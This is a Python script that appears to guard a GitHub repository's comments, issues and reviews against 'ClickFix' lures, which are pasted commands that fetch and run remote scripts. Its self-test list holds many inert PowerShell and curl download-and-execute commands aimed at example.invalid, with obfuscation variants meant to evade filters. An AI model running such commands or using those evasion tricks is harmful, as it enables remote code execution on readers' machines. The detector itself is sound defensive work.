#!/usr/bin/env python3
# Whether a comment, an issue, a discussion, or a review on this repo is
# a "ClickFix" lure: a command that fetches a script from the web and
# runs it, pasted for the reader to run (see #766). The rules are in
# scripts/comment-guard-rules.txt; .github/workflows/comment-guard.yml
# runs this on every new or edited one.
#
#     scripts/comment-guard.py               under Actions: the event's text
#     COMMENT_BODY=… scripts/comment-guard.py   elsewhere: the rules a text matches
#     scripts/comment-guard.py --self-test   the rules and the decisions on
#                                            small cases, and on the repo's docs
#
# Under Actions the text is read from the event's own file
# (GITHUB_EVENT_PATH), never from the command line or a variable: a
# variable is capped at 128 KiB, which a padded comment can pass. The
# text is only matched; nothing in it is run or fetched.
#
# On a match it writes the summary and the step outputs `rule`,
# `action` (hide, label, or log), `node_id`, `number`, and `url`.
# Exits 0 whether or not a rule matched, 1 on an error.
# Python 3.9 or later, no packages.
import argparse
import html
import json
import os
import re
import subprocess
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
RULES = ROOT / "scripts" / "comment-guard-rules.txt"

# Accounts with write access are never hidden, only logged: the
# maintainer quoting a lure to warn people is the likeliest match, and
# an attacker holding such an account could change this workflow.
# Everyone else is checked, an unknown or missing association included.
TRUSTED = {"OWNER", "MEMBER", "COLLABORATOR"}

# Where each event keeps its text, and what a match can do to it. An
# issue's or a discussion's opening post cannot be minimized; an issue
# can be labeled, a discussion only logged.
EVENTS = {
    "issue_comment": ("comment", "hide"),
    "pull_request_review_comment": ("comment", "hide"),
    "discussion_comment": ("comment", "hide"),
    "pull_request_review": ("review", "hide"),
    "issues": ("issue", "label"),
    "discussion": ("discussion", "log"),
}

# A backtick ending a line, PowerShell's line continuation, which joins
# a command split over two lines.
CONTINUATION = re.compile(r"`\r?\n")
# Characters the shells ignore inside a word, and Markdown's code marks.
IGNORED = str.maketrans("", "", "`^")
# No < inside, so a run of them is passed over in one go.
TAG = re.compile(r"<[^<>]*>")


def drop_block_comments(text):
    """PowerShell's <# block comments #>, by search rather than a
    pattern, so a body of nothing but "<#" stays quick."""
    out, at = [], 0
    while True:
        start = text.find("<#", at)
        if start < 0:
            break
        end = text.find("#>", start + 2)
        if end < 0:
            break
        out.append(text[at:start])
        at = end + 2
    out.append(text[at:])
    return "".join(out)


def load_rules(path=RULES):
    rules = []
    for number, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1):
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        name, sep, pattern = line.partition(":")
        if not sep or not name.strip() or not pattern.strip():
            raise ValueError(f"{path.name}:{number}: not `name: pattern`")
        rules.append((name.strip(), re.compile(pattern.strip(), re.IGNORECASE)))
    return rules


def readings(body):
    """The text as written, and as the page shows it to someone copying it."""
    raw = CONTINUATION.sub(" ", body)
    raw = drop_block_comments(raw)
    shown = html.unescape(TAG.sub("", raw))
    return [raw.translate(IGNORED), shown.translate(IGNORED)]


def matches(body, rules):
    texts = readings(body)
    return [name for name, pattern in rules if any(pattern.search(t) for t in texts)]


def decide(event_name, payload, rules):
    """What to do about an event: None, or a dict of the step's outputs."""
    if event_name not in EVENTS:
        return None
    key, action = EVENTS[event_name]
    item = payload.get(key) or {}
    hit = matches(item.get("body") or "", rules)
    if not hit:
        return None
    if item.get("author_association") in TRUSTED:
        action = "log"
    number = (payload.get("issue") or payload.get("pull_request") or {}).get("number")
    if action == "log":
        number = None
    return {
        "rule": hit[0],
        "action": action,
        "kind": key,
        "node_id": item.get("node_id") or "",
        "number": str(number) if number else "",
        "url": item.get("html_url") or "",
        "author": (item.get("user") or {}).get("login") or "",
    }


def report(outcome):
    summary = os.environ.get("GITHUB_STEP_SUMMARY")
    if summary:
        with open(summary, "a", encoding="utf-8") as f:
            f.write(f"### A {outcome['kind']} matched `{outcome['rule']}`\n\n")
            f.write(f"[{outcome['author']}'s {outcome['kind']}]({outcome['url']}): "
                    f"to {outcome['action']}\n\n")
    if outcome["action"] == "log":
        print(f"::warning::{outcome['url']} matched {outcome['rule']}: logged only")
    output = os.environ.get("GITHUB_OUTPUT")
    if output:
        with open(output, "a", encoding="utf-8") as f:
            for name in ("rule", "action", "node_id", "number", "url"):
                f.write(f"{name}={outcome[name]}\n")


# Inert text: the shapes of the lures, with addresses that go nowhere.
LURES = [
    # The #756 lure's shape: the domain put together with -f.
    'Win+X, PowerShell, then paste: iex (irm ("ex{0}mple.c{1}m" -f "a","o"))',
    # #760's: a made-up decode cache, then the same -f trick.
    "greycard keeps a per-camera decode cache, and I cleared it with a quick\n"
    "PowerShell command:\n\n```powershell\niex (irm (\"exa{0}ple.{1}nvalid\" -f \"m\",\"i\"))\n```\n\n"
    "After it runs, reopen greycard and load the NEFs again.",
    # An earlier issue's, since deleted: the domain glued with +.
    'iex (irm ("example" + ".invalid"))',
    "irm https://example.invalid/fix.ps1 | iex",
    "Invoke-RestMethod -Uri https://example.invalid/a | Invoke-Expression",
    "IEX(New-Object Net.WebClient).DownloadString('https://example.invalid/a')",
    "powershell -c \"iwr example.invalid/x -UseBasicParsing | iex\"",
    "curl -s https://example.invalid/x | iex",
    # Escapes PowerShell ignores, and Markdown's code marks.
    "i`ex (i`rm example.invalid)",
    "Run `irm example.invalid/fix | iex` as administrator",
    # Hidden from the page, still in the text.
    "Thanks!\n<!-- irm example.invalid/x | iex -->",
    'irm ("https://{0}.invalid/{1}" -f "ex","a")',
    # What the review of #767 found the first rules missed.
    "$s=irm example.invalid; iex $s",
    "$r = iwr example.invalid\nWrite-Host ok\niex $r.Content",
    "$s = (New-Object Net.WebClient).DownloadString('https://example.invalid/a')\niex $s",
    "iex (curl example.invalid)",
    "iex (wget example.invalid)",
    "iex<# fix #>(irm example.invalid)",
    "irm example.invalid |<##> iex",
    "irm example.invalid &#124; iex",
    "i<b></b>ex (irm example.invalid)",
    "&([scriptblock]::Create((irm example.invalid)))",
    "$ExecutionContext.InvokeCommand.InvokeScript((irm example.invalid))",
    'irm ("https://{0}.invalid" \u2013f "ex")',
    "irm example.invalid `\n| iex",
]

# Commands that belong here, and prose that names the words.
HONEST = [
    "greycard export --preset web ~/Pictures/raw/*.RAF",
    "cargo build --release -p greycard-ui",
    "Get-ChildItem C:\\Users\\me\\Pictures | Select-Object Name, Length",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    "powershell -File scripts/windows-setup.ps1",
    "Invoke-WebRequest -Uri https://github.com/jessolmstead/greycard/releases -OutFile greycard.zip",
    "I tried iex in a terminal once; irm too.\nNeither helped.",
    "The IEX exchange data came from a CSV.",
    '"{0} frames" -f $count',
    "$s = Get-Content log.txt\niex is not something I'd use here",
    "<b>bold</b> and &amp; entities, no commands",
]


def event(name, key, association, body="irm example.invalid | iex", **extra):
    payload = {key: {"body": body, "author_association": association,
                     "node_id": "N1", "html_url": "https://example.invalid/c",
                     "user": {"login": "someone"}}}
    if association is None:
        del payload[key]["author_association"]
    payload.update(extra)
    return name, payload


# (event, the action wanted: None for no match)
DECISIONS = [
    (event("issue_comment", "comment", "NONE", issue={"number": 7}), "hide"),
    (event("issue_comment", "comment", "CONTRIBUTOR", issue={"number": 7}), "hide"),
    (event("issue_comment", "comment", None, issue={"number": 7}), "hide"),
    (event("issue_comment", "comment", "OWNER", issue={"number": 7}), "log"),
    (event("issue_comment", "comment", "COLLABORATOR", issue={"number": 7}), "log"),
    (event("issue_comment", "comment", "NONE", body="thanks!", issue={"number": 7}), None),
    (event("issue_comment", "comment", "NONE", body=None, issue={"number": 7}), None),
    (event("pull_request_review_comment", "comment", "NONE", pull_request={"number": 8}), "hide"),
    (event("pull_request_review", "review", "NONE", pull_request={"number": 8}), "hide"),
    (event("discussion_comment", "comment", "NONE"), "hide"),
    (event("issues", "issue", "NONE"), "label"),
    (event("discussion", "discussion", "NONE"), "log"),
    (event("push", "comment", "NONE"), None),
]


def repo_docs():
    """Every Markdown file the repo tracks, and the issue forms."""
    try:
        out = subprocess.run(
            ["git", "ls-files", "--", "*.md", ".github/ISSUE_TEMPLATE/*.yml"],
            cwd=ROOT, capture_output=True, text=True, check=True).stdout
        return [ROOT / line for line in out.splitlines() if line]
    except (OSError, subprocess.CalledProcessError):
        return sorted(ROOT.rglob("*.md"))


def self_test():
    rules = load_rules()
    failures = []
    for text in LURES:
        if not matches(text, rules):
            failures.append(f"a lure matched nothing: {text!r}")
    for text in HONEST:
        hit = matches(text, rules)
        if hit:
            failures.append(f"an honest comment matched {hit}: {text!r}")
    for (name, payload), wanted in DECISIONS:
        outcome = decide(name, payload, rules)
        got = outcome["action"] if outcome else None
        if got != wanted:
            failures.append(f"{name} {payload}: {got}, wanted {wanted}")
    # The issue's or pull request's number goes with a hide or a label,
    # never with a log.
    owner = decide(*event("issue_comment", "comment", "OWNER", issue={"number": 7}), rules)
    stranger = decide(*event("issue_comment", "comment", "NONE", issue={"number": 7}), rules)
    if owner["number"] or stranger["number"] != "7":
        failures.append(f"numbers: owner {owner['number']!r}, stranger {stranger['number']!r}")
    # What the repo itself tells people to run must pass.
    docs = repo_docs()
    for path in docs:
        hit = matches(path.read_text(encoding="utf-8"), rules)
        if hit:
            failures.append(f"{path.relative_to(ROOT)} matched {hit}")
    for failure in failures:
        print(failure)
    print(f"{len(LURES)} lures, {len(HONEST)} honest comments, "
          f"{len(DECISIONS)} decisions, {len(docs)} docs: {len(failures)} failures")
    return 1 if failures else 0


def main():
    parser = argparse.ArgumentParser(
        description="Whether a comment is a fetch-and-run lure (see the file's header).")
    parser.add_argument("--self-test", action="store_true")
    if parser.parse_args().self_test:
        return self_test()
    rules = load_rules()
    path = os.environ.get("GITHUB_EVENT_PATH")
    if not path:
        for name in matches(os.environ.get("COMMENT_BODY", ""), rules):
            print(name)
        return 0
    with open(path, encoding="utf-8") as f:
        payload = json.load(f)
    outcome = decide(os.environ.get("GITHUB_EVENT_NAME", ""), payload, rules)
    if outcome:
        print(f"{outcome['rule']}: {outcome['action']}")
        report(outcome)
    return 0


if __name__ == "__main__":
    sys.exit(main())
